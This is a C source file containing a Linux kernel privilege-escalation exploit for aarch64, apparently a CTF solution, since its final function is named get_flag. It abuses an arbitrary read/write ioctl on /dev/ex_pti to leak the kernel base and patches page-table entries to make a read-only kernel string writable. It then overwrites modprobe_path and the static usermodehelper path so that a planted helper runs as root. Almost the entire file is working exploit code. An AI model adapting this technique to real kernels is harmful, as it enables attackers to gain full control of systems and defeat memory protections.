// aarch64-none-linux-gnu-gcc -O2 -static -I. mte_ctl.c -o mte_ctl
#include <stdio.h>
#include <stdlib.h>
#include <stdbool.h>
#include <stdint.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/ioctl.h>
#include "mte_ex_ioctl.h"
#include "roguard_kernel_layout.h"
__u64 phys_offset;

static int do_ioctl(int fd, unsigned long req, void *arg)
{
    if (ioctl(fd, req, arg) < 0) { perror("ioctl"); return -1; }
    return 0;
}

static int kread64(int fd, __u64 kaddr, __u64 *out)
{
    struct ex_ioc_data req = {
        .kaddr    = kaddr,
        .len      = 8,
        .user_buf = (__u64)out,
    };
    return do_ioctl(fd, EX_IOC_AAR, &req);
}

static int kwrite64(int fd, __u64 kaddr, __u64 val)
{
    struct ex_ioc_data req = {
        .kaddr    = kaddr,
        .len      = 8,
        .user_buf = val,
    };
    return do_ioctl(fd, EX_IOC_AAW, &req);
}

static int make_static_usermodehelper_rw(int fd, __u64 kpgd_base, __u64 static_va)
{
    __u64 target_va = static_va;
    __u64 pgd_index = PGD_INDEX(target_va);
    __u64 pmd_index = PMD_INDEX(target_va);
    __u64 pte_index = PTE_INDEX(target_va);

    __u64 pgd_entry_va = kpgd_base + pgd_index * sizeof(__u64);
    __u64 desc;

    printf("\t[*] PGD base  : 0x%016llx\n", (unsigned long long)kpgd_base);
    printf("\t[*] target VA : 0x%016llx\n", (unsigned long long)target_va);
    // printf("\t[*] PGD idx   : 0x%llx\n", (unsigned long long)pgd_index);
    // printf("\t[*] PMD idx   : 0x%llx\n", (unsigned long long)pmd_index);
    // printf("\t[*] PTE idx   : 0x%llx\n", (unsigned long long)pte_index);
    printf("\t[*] PGD entry @ 0x%016llx\n", (unsigned long long)pgd_entry_va);

    if (kread64(fd, pgd_entry_va, &desc)) return -1;
    printf("\t[*] PGD entry val = 0x%016llx\n", (unsigned long long)desc);

    __u64 pmd_table_va = roguard_pte_to_va(desc, phys_offset);
    printf("\t[*] PMD table VA = 0x%016llx\n", (unsigned long long)pmd_table_va);

    __u64 pmd_entry_va = pmd_table_va + pmd_index * sizeof(__u64);
    printf("\t[*] PMD entry @ 0x%016llx\n", (unsigned long long)pmd_entry_va);

    if (kread64(fd, pmd_entry_va, &desc)) return -1;
    printf("\t[*] PMD entry old = 0x%016llx\n", (unsigned long long)desc);

    __u64 old = desc;
    __u64 newv;

    // Check if PMD is a table (bits [1:0] == 11) or a block (bits [1:0] == 01)
    if ((desc & 0x3) == 0x3) {
        // PMD points to PTE table
        printf("\t[*] PMD is table, descending to PTE level\n");

        __u64 pte_table_va = roguard_pte_to_va(desc, phys_offset);
        printf("\t[*] PTE table VA = 0x%016llx\n", (unsigned long long)pte_table_va);

        __u64 pte_entry_va = pte_table_va + pte_index * sizeof(__u64);
        printf("\t[*] PTE entry @ 0x%016llx\n", (unsigned long long)pte_entry_va);

        if (kread64(fd, pte_entry_va, &desc)) return -1;
        printf("\t[*] PTE entry old = 0x%016llx\n", (unsigned long long)desc);

        old = desc;
        newv = old & ~(AP1_BIT | AP2_BIT);  // AP[2:1] = 00 → EL0/EL1 RW

        if (newv == old) {
            puts("\t[*] PTE AP already 00 (no change)");
            return 0;
        }

        if (kwrite64(fd, pte_entry_va, (__u64)&newv)) return -1;
        printf("\t[*] PTE entry patched: old=0x%016llx -> new=0x%016llx\n",
               (unsigned long long)old, (unsigned long long)newv);

        if (kread64(fd, pte_entry_va, &desc) == 0) {
            printf("\t[*] PTE entry now = 0x%016llx\n", (unsigned long long)desc);
        }
    } else if ((desc & 0x3) == 0x1) {
        // PMD is a block (huge page)
        printf("\t[*] PMD is block, modifying PMD directly\n");

        newv = old & ~(AP1_BIT | AP2_BIT);  // AP[2:1] = 00 → EL0/EL1 RW

        if (newv == old) {
            puts("\t[*] PMD AP already 00 (no change)");
            return 0;
        }

        if (kwrite64(fd, pmd_entry_va, (__u64)&newv)) return -1;
        printf("\t[*] PMD entry patched: old=0x%016llx -> new=0x%016llx\n",
               (unsigned long long)old, (unsigned long long)newv);

        if (kread64(fd, pmd_entry_va, &desc) == 0) {
            printf("\t[*] PMD entry now = 0x%016llx\n", (unsigned long long)desc);
        }
    } else {
        // Invalid or unexpected PMD type
        printf("\t[!] Unexpected PMD descriptor type: 0x%016llx\n", (unsigned long long)desc);
        return -1;
    }

    return 0;
}

// https://lkmidas.github.io/posts/20210223-linux-kernel-pwn-modprobe/
void get_flag(void){
    puts("[*] Returned to userland, setting up for fake modprobe");
    
    system(ROGUARD_SHARED_UMH_SETUP_CMD);
    system("chmod +x " ROGUARD_SHARED_UMH_PATH);

    system("echo -ne '\\xff\\xff\\xff\\xff' > /tmp/dummy");
    system("chmod +x /tmp/dummy");

    puts("[*] Run unknown file");
    system("/tmp/dummy");
    system("ls -al /tmp/");

    exit(0);
}

int main(int argc, char **argv)
{
    int fd = open("/dev/ex_pti", O_RDWR);
    if (fd < 0) { perror("open"); return 1; }

    __u64 value = 0;
    __u64 linear_base = ROGUARD_SHARED_LINEAR_BASE;
    __u64 regoffset_table = linear_base + ROGUARD_SHARED_REGOFFSET_TABLE_OFFSET;
    phys_offset = ROGUARD_SHARED_PHYS_OFFSET;
    kread64(fd, regoffset_table, &value);
    printf("[*] original value @ 0x%016llx\n", value);

    __u64 kbase = value - ROGUARD_SHARED_KBASE_LEAK_DELTA;
    __u64 modprobe_path_static = kbase + ROGUARD_SHARED_MODPROBE_PATH_STATIC_OFFSET;
    __u64 modprobe_path = kbase + ROGUARD_SHARED_MODPROBE_PATH_OFFSET;

    __u64 kpgd_base = kbase + ROGUARD_SHARED_KPGD_BASE_OFFSET;
    __u64 memstart_addr = kbase + ROGUARD_SHARED_MEMSTART_ADDR_OFFSET;
    
    printf("[*] kbase @ 0x%016llx\n", kbase);
    printf("[*] modprobe_path_static @ 0x%016llx\n", modprobe_path_static);
    printf("[*] modprobe_path @ 0x%016llx\n", modprobe_path);
    
    puts("[*] change PTE permission of STATIC_USERMODEHELPER_PATH");
    if (make_static_usermodehelper_rw(fd, kpgd_base, modprobe_path_static)) {
        fprintf(stderr, "[-] failed to make STATIC_USERMODEHELPER_PATH RW\n");
        return 1;
    }
    
    puts("[*] wait until TLB cache (maybe?)");
    sleep(5);

    puts("[*] overwrite STATIC_USERMODEHELPER_PATH with \"" ROGUARD_SHARED_UMH_PATH "\"");
    kwrite64(fd, modprobe_path_static, (__u64)ROGUARD_SHARED_UMH_PATH_PADDED);

    puts("[*] overwrite modprobe_path with \"/system/bin/modprobe\"");
    kwrite64(fd, modprobe_path, (__u64)"/hello\x00\x00");

    get_flag();

    close(fd);
    return 0;
}
